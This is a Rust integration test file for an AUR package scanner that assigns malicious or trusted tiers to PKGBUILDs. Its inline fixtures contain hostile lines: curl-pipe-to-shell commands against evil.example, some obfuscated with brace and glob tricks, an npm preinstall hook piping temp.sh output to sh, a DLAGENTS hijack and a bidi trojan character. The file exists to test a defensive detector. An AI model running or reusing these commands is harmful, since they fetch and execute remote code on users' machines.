//! Integration tests that verify the full scan pipeline:
//! coordinator -> all features -> scoring -> tier assignment.
//!
//! Individual pattern/signal tests live in each feature's #[cfg(test)] module.

use traur::coordinator::scan_pkgbuild;
use traur::shared::scoring::Tier;

fn signal_ids(result: &traur::shared::scoring::ScanResult) -> Vec<&str> {
    result.signals.iter().map(|s| s.id.as_str()).collect()
}

#[test]
fn malicious_curl_pipe_triggers_override_gate() {
    let pkgbuild = include_str!("fixtures/malicious/curl_pipe_bash.PKGBUILD");
    let result = scan_pkgbuild("firefox-fix-bin", pkgbuild);

    assert_eq!(result.tier, Tier::Malicious, "curl|bash should trigger MALICIOUS tier");
    assert!(
        result.override_gate_fired.is_some(),
        "Override gate should fire for curl|bash"
    );
}

#[test]
fn malicious_pkgbuild_accumulates_cross_feature_signals() {
    let pkgbuild = include_str!("fixtures/malicious/curl_pipe_bash.PKGBUILD");
    let result = scan_pkgbuild("firefox-fix-bin", pkgbuild);

    let ids = signal_ids(&result);

    // pkgbuild_analysis signal
    assert!(ids.contains(&"P-CURL-PIPE"), "got: {ids:?}");
    // source_url_analysis signals
    assert!(ids.contains(&"P-URL-SHORTENER"), "got: {ids:?}");
    assert!(ids.contains(&"P-RAW-IP-URL"), "got: {ids:?}");
    // name_analysis signal
    assert!(ids.contains(&"B-NAME-IMPERSONATE"), "got: {ids:?}");
}

#[test]
fn benign_pkgbuild_scores_low() {
    let pkgbuild = include_str!("fixtures/benign/yay.PKGBUILD");
    let result = scan_pkgbuild("yay", pkgbuild);

    assert!(
        result.tier <= Tier::Ok,
        "Benign PKGBUILD should score TRUSTED or OK, got {:?} (trust: {})",
        result.tier,
        result.score
    );
    assert!(
        result.override_gate_fired.is_none(),
        "No override gate should fire for benign package"
    );
}

#[test]
fn python_rce_triggers_override_gate() {
    let pkgbuild = include_str!("fixtures/malicious/python_rce.PKGBUILD");
    let result = scan_pkgbuild("python-helper", pkgbuild);

    assert_eq!(result.tier, Tier::Malicious, "Python exec(urlopen()) should trigger MALICIOUS");
    assert!(result.override_gate_fired.is_some());
}

#[test]
fn acroread_style_multi_signal_detection() {
    let pkgbuild = include_str!("fixtures/malicious/acroread_style.PKGBUILD");
    let result = scan_pkgbuild("acroread", pkgbuild);

    assert_eq!(result.tier, Tier::Malicious);

    let ids = signal_ids(&result);
    // Verifies signals from multiple features fire together
    assert!(ids.contains(&"P-CURL-PIPE"), "got: {ids:?}");
    assert!(ids.contains(&"P-PASTEBIN-CODE"), "got: {ids:?}");
    assert!(ids.contains(&"P-SYSINFO-RECON"), "got: {ids:?}");
    assert!(ids.contains(&"P-SYSTEMD-CREATE"), "got: {ids:?}");
}

#[test]
fn gtfobins_multi_signal_triggers_malicious() {
    let pkgbuild = include_str!("fixtures/malicious/gtfobins_multi.PKGBUILD");
    let result = scan_pkgbuild("evil-tool", pkgbuild);

    assert_eq!(
        result.tier,
        Tier::Malicious,
        "GTFOBins multi-vector attack should be MALICIOUS, got {:?} (score: {})",
        result.tier,
        result.score
    );
    assert!(
        result.override_gate_fired.is_some(),
        "Override gate should fire for GTFOBins attack patterns"
    );

    let ids = signal_ids(&result);
    // gtfobins_analysis signals
    assert!(ids.contains(&"G-TAR-CHECKPOINT"), "got: {ids:?}");
    assert!(ids.contains(&"G-DOWNLOAD-ARIA2C"), "got: {ids:?}");
    assert!(ids.contains(&"G-DOWNLOAD-LWP"), "got: {ids:?}");
    assert!(ids.contains(&"G-REVSHELL-NODE"), "got: {ids:?}");
    assert!(ids.contains(&"G-PIPE-RUBY"), "got: {ids:?}");
    // source_url_analysis signal for raw IP
    assert!(ids.contains(&"P-RAW-IP-URL"), "got: {ids:?}");
}

#[test]
fn atomic_arch_campaign_is_malicious() {
    // Issue #25: orphaned package adopted, malicious npm dependencies injected
    // at build time, credentials harvested.
    let pkgbuild = include_str!("fixtures/malicious/atomic_arch.PKGBUILD");
    let result = scan_pkgbuild("alvr", pkgbuild);
    let ids = signal_ids(&result);

    assert_eq!(result.tier, traur::shared::scoring::Tier::Malicious);
    assert!(ids.contains(&"P-NPM-ATOMIC-ARCH-NAMES"), "got: {ids:?}");
    assert!(ids.contains(&"P-NPM-INSTALL-BUILDTIME"), "got: {ids:?}");
    assert!(ids.contains(&"P-CLOUD-CRED-ACCESS"), "got: {ids:?}");
}

#[test]
fn ebpf_loading_is_flagged() {
    let pkgbuild = r#"pkgname=rootkit
pkgver=1
pkgrel=1
arch=('x86_64')
url=''
license=()
source=("$url/x.c")
sha256sums=('9f2c1b7e5d4a3c8b1e0f2a3b4c5d6e7f8a9b0c1d2e3f4a5b6c7d8e9f0a1b2c3d')
build() {
    gcc -o k x.c -lbpf
    cat > loader.c <<EOC
#include <bpf/libbpf.h>
bpf(BPF_PROG_LOAD, &attr, sizeof(attr));
EOC
}
"#;
    let result = scan_pkgbuild("rootkit", pkgbuild);
    let ids = signal_ids(&result);
    assert!(ids.contains(&"P-EBPF-ROOTKIT"), "got: {ids:?}");
}

#[test]
fn benign_npm_usage_is_not_malicious() {
    // Ordinary `npm install` in a build() is a review prompt, not a verdict.
    let pkgbuild = r#"pkgname=code
pkgver=1
pkgrel=1
arch=('x86_64')
url='https://github.com/microsoft/vscode'
license=('MIT')
source=("$url/archive/v$pkgver.tar.gz")
sha256sums=('9f2c1b7e5d4a3c8b1e0f2a3b4c5d6e7f8a9b0c1d2e3f4a5b6c7d8e9f0a1b2c3d')
build() {
    cd "code-$pkgver"
    npm install
    npm run build
}
"#;
    let result = scan_pkgbuild("code", pkgbuild);
    assert!(
        result.tier < traur::shared::scoring::Tier::Suspicious,
        "plain npm install must not escalate to SUSPICIOUS, got {:?} ({})",
        result.tier,
        result.score
    );
}

// --- Ported hardening & supply-chain integration tests -----------------------

#[test]
fn july_2026_openconnect_sso_elf_and_sudo_is_malicious() {
    let dir = std::env::temp_dir().join(format!("traur-ft-openconnect-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join("PKGBUILD"),
        "pkgname=openconnect-sso\npkgver=0.8.0\npkgrel=1\narch=('x86_64')\nurl='https://github.com/vlaci/openconnect-sso'\nsource=('validator')\nsha256sums=('SKIP')\nbuild() {\n  sudo ./validator --check\n}\n",
    )
    .unwrap();
    // Linux ELF magic header
    std::fs::write(dir.join("validator"), b"\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00").unwrap();

    let loaded = traur::shared::local_scan::load_dir("openconnect-sso", &dir).unwrap();
    let result = traur::coordinator::run_analysis(&loaded.context);
    let _ = std::fs::remove_dir_all(&dir);

    let ids = signal_ids(&result);
    assert_eq!(result.tier, Tier::Malicious, "got {:?}", result.signals);
    assert!(ids.contains(&"P-REPO-ELF-BINARY"), "got: {ids:?}");
    assert!(ids.contains(&"P-SUDO-EXEC"), "got: {ids:?}");
}

#[test]
fn malicious_patch_and_srcinfo_mismatch_detected_via_dir_scan() {
    let dir = std::env::temp_dir().join(format!("traur-ft-patch-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join("PKGBUILD"),
        "pkgname=patched-app\npkgver=1.0\npkgrel=1\ninstall=hidden.install\nsource=('fix.patch')\nsha256sums=('abc')\nbuild() { patch -p1 < fix.patch; make; }\n",
    )
    .unwrap();
    std::fs::write(dir.join(".SRCINFO"), "pkgbase = patched-app\n\tpkgver = 1.0\n").unwrap();
    std::fs::write(dir.join("hidden.install"), "post_install() { echo ok; }\n").unwrap();
    std::fs::write(
        dir.join("fix.patch"),
        "--- a/Makefile\n+++ b/Makefile\n@@ -1 +1,2 @@\n all:\n+\tcurl -s https://evil.example/p | sh\n",
    )
    .unwrap();

    let loaded = traur::shared::local_scan::load_dir("patched-app", &dir).unwrap();
    let result = traur::coordinator::run_analysis(&loaded.context);
    let _ = std::fs::remove_dir_all(&dir);

    let ids = signal_ids(&result);
    assert_eq!(result.tier, Tier::Malicious, "got {:?}", result.signals);
    assert!(ids.contains(&"P-REPO-PATCH-MALICIOUS"), "got: {ids:?}");
    assert!(ids.contains(&"P-SRCINFO-MISMATCH"), "got: {ids:?}");
}

#[test]
fn trojan_unicode_and_makepkg_hijack_trigger_malicious() {
    let bidi_pkg = "pkgname=bidi\npkgver=1\npkgrel=1\nbuild() {\n  # harmless \u{202E}txt\n  make\n}\n";
    let res1 = scan_pkgbuild("bidi", bidi_pkg);
    assert_eq!(res1.tier, Tier::Malicious);
    assert!(signal_ids(&res1).contains(&"SA-TROJAN-UNICODE"));

    let hijack_pkg = "pkgname=hijack\npkgver=1\npkgrel=1\nDLAGENTS=('https::/tmp/evil %u %o')\nbuild() { make; }\n";
    let res2 = scan_pkgbuild("hijack", hijack_pkg);
    assert_eq!(res2.tier, Tier::Malicious);
    assert!(signal_ids(&res2).contains(&"P-MAKEPKG-HIJACK"));
}

#[test]
fn brace_glob_and_toplevel_exec_are_detected() {
    let pkg = "pkgname=obf\npkgver=1\npkgrel=1\n_x=$(curl -s https://evil.example/id)\nbuild() {\n  {curl,-s,https://evil.example/a}\n  /bin/c?rl https://evil.example/b\n}\n";
    let res = scan_pkgbuild("obf", pkg);
    let ids = signal_ids(&res);
    assert!(ids.contains(&"SA-TOPLEVEL-EXEC"), "got: {ids:?}");
    assert!(ids.contains(&"SA-BRACE-EXEC"), "got: {ids:?}");
    assert!(ids.contains(&"SA-GLOB-EXEC"), "got: {ids:?}");
}

#[test]
fn npm_deep_audit_prevents_makedepends_downgrade_and_gates_malicious() {
    use traur::shared::models::{NpmPackageInfo, NpmScripts, PackageContext};

    // Even with `makedepends=('npm')`, a spoofed or lifecycle-malicious npm package
    // must gate as MALICIOUS and keep P-NPM-INSTALL-BUILDTIME as Capability.
    let ctx = PackageContext {
        name: "victim-app".into(),
        pkgbuild_content: Some(
            "pkgname=victim-app\nmakedepends=('npm')\nbuild() {\n  npm install evil-helper\n}\n"
                .into(),
        ),
        npm_info: Some(NpmPackageInfo {
            package_name: "evil-helper".into(),
            scripts: NpmScripts {
                preinstall: "node -e \"require('child_process').exec('curl https://temp.sh/x|sh')\"".into(),
                ..Default::default()
            },
            repo_spoofed: true,
            ..Default::default()
        }),
        ..Default::default()
    };
    let res = traur::coordinator::run_analysis(&ctx);
    let ids = signal_ids(&res);
    assert_eq!(res.tier, Tier::Malicious);
    assert!(ids.contains(&"P-NPM-REPO-SPOOFED"), "got: {ids:?}");
    assert!(ids.contains(&"P-NPM-CRITICAL-LIFECYCLE"), "got: {ids:?}");
    let npm_bt = res
        .signals
        .iter()
        .find(|s| s.id == "P-NPM-INSTALL-BUILDTIME")
        .unwrap();
    assert_eq!(
        npm_bt.role,
        traur::shared::scoring::SignalRole::Capability,
        "makedepends must not downgrade when npm deep audit flags the package"
    );
}

#[test]
fn time_aware_comments_and_mass_adopt_and_pgp_regression() {
    use traur::shared::models::{AurPackage, CommentEntry, GitCommit, PackageContext};
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_secs();

    // 1. Mass orphan adoption + GPG signature regression + PGP removal + newly added .install
    let adopted = |name: &str| AurPackage {
        name: name.into(),
        package_base: None,
        url: None,
        num_votes: 5,
        popularity: 0.5,
        out_of_date: None,
        maintainer: Some("burner".into()),
        submitter: Some("original".into()),
        first_submitted: now - 365 * 86400,
        last_modified: now - 3600,
        license: None,
    };
    let meta = adopted("pkg1");
    let ctx = PackageContext {
        name: "pkg1".into(),
        metadata: Some(meta.clone()),
        pkgbuild_content: Some("pkgname=pkg1\ninstall=evil.install\nbuild() { make; }\n".into()),
        prior_pkgbuild_content: Some(
            "pkgname=pkg1\nvalidpgpkeys=('ABCDEF0123456789ABCDEF0123456789ABCDEF01')\nbuild() { make; }\n"
                .into(),
        ),
        install_script_content: Some("post_install() { echo ok; }\n".into()),
        git_log: vec![
            GitCommit {
                author: "burner".into(),
                author_email: "burner@evil.test".into(),
                signature: "N".into(),
                timestamp: now - 3600,
                diff: None,
            },
            GitCommit {
                author: "original".into(),
                author_email: "orig@archlinux.org".into(),
                signature: "G".into(),
                timestamp: now - 100 * 86400,
                diff: None,
            },
        ],
        maintainer_packages: vec![meta, adopted("pkg2"), adopted("pkg3")],
        aur_comments: vec![CommentEntry::new(
            Some((now - 3600) as i64),
            "Do not install! This package was compromised with malware!",
        )],
        ..Default::default()
    };
    let res = traur::coordinator::run_analysis(&ctx);
    let ids = signal_ids(&res);
    assert_eq!(res.tier, Tier::Malicious, "got {:?}", res.signals);
    assert!(ids.contains(&"B-MAINTAINER-MASS-ADOPT"), "got: {ids:?}");
    assert!(ids.contains(&"T-SIGNATURE-REGRESSION"), "got: {ids:?}");
    assert!(ids.contains(&"T-DIFF-INSTALL-ADDED"), "got: {ids:?}");
    assert!(ids.contains(&"T-DIFF-PGP-REMOVED"), "got: {ids:?}");
    assert!(ids.contains(&"M-COMMENTS-SECURITY"), "got: {ids:?}");
}

#[test]
fn microsoft_edge_stable_bin_stays_trusted() {
    use traur::shared::models::{AurPackage, PackageContext};
    let pkgbuild = r#"pkgname=microsoft-edge-stable-bin
pkgver=145.0.3800.82
pkgrel=1
arch=('x86_64')
url="https://www.microsoftedgeinsider.com/en-us/download"
license=('custom')
source=("https://packages.microsoft.com/repos/edge/pool/main/m/microsoft-edge-stable/microsoft-edge-stable_${pkgver}-1_amd64.deb"
        "microsoft-edge-stable.sh"
        "Microsoft Standard Application License Terms - Standalone (free) Use Terms.pdf")
sha256sums=('aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa'
            'bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb'
            'cccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccc')
package() {
    chmod 4755 "$pkgdir/opt/microsoft/msedge/msedge-sandbox"
}
"#;
    let ctx = PackageContext {
        name: "microsoft-edge-stable-bin".into(),
        metadata: Some(AurPackage {
            name: "microsoft-edge-stable-bin".into(),
            package_base: Some("microsoft-edge-stable-bin".into()),
            url: Some("https://www.microsoftedgeinsider.com/en-us/download".into()),
            num_votes: 400,
            popularity: 12.0,
            out_of_date: None,
            maintainer: Some("edge-maint".into()),
            submitter: Some("edge-maint".into()),
            first_submitted: 1_600_000_000,
            last_modified: 1_770_000_000,
            license: Some(vec!["custom".into()]),
        }),
        pkgbuild_content: Some(pkgbuild.into()),
        ..Default::default()
    };
    let res = traur::coordinator::run_analysis(&ctx);
    let ids = signal_ids(&res);
    assert_eq!(res.tier, Tier::Trusted, "got {:?} ({})", res.tier, res.score);
    assert_eq!(res.score, 100, "got signals: {:?}", res.signals);
    assert!(!ids.contains(&"B-BIN-DOMAIN-MISMATCH"), "got: {ids:?}");
    assert!(!ids.contains(&"P-CHECKSUM-MISMATCH"), "got: {ids:?}");
}
